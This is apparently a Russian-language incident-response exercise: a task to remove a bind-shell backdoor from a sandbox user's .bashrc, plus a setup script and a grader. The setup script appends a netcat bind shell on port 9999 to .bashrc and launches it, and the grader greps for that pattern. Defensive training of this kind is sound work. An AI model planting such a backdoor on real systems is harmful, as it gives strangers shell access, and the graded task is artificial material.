# Инцидент
При каждом входе пользователя `sandbox` в систему автоматически запускается скрытый слушающий процесс (bind shell) на порту 9999. Проверьте файл `~/.bashrc` и найдите вредоносную строку, открывающую порт. Удалите её. Также завершите процесс, если он активен, и закройте порт. Создайте файл `/home/sandbox/bashrc_clean.txt` со словом `CLEAN`.
break.sh
#!/bin/bash
# Устанавливаем netcat-traditional, если нет
apt-get install -y netcat-traditional 2>/dev/null || true

# Добавляем бэкдор в .bashrc (bind shell)
echo 'nc -lvp 9999 -e /bin/bash &' >> /home/sandbox/.bashrc
chown sandbox:sandbox /home/sandbox/.bashrc

# Запускаем процесс от sandbox, чтобы порт был активен
sudo -u sandbox nohup bash -c 'nc -lvp 9999 -e /bin/bash' &>/dev/null &
disown
check.sh
#!/bin/bash
FLAG_FILE="/home/sandbox/bashrc_clean.txt"
if [ ! -f "$FLAG_FILE" ] || [ "$(cat $FLAG_FILE)" != "CLEAN" ]; then
    echo "Флаг не установлен."; exit 1
fi

# Проверяем, что строка удалена из .bashrc
if grep -q 'nc.*-e.*bash' /home/sandbox/.bashrc; then
    echo "Вредоносная строка не удалена из .bashrc."; exit 1
fi

# Проверяем, что порт 9999 не прослушивается
if ss -tlnp | grep -q ':9999'; then
    echo "Порт 9999 всё ещё открыт."; exit 1
fi

exit 0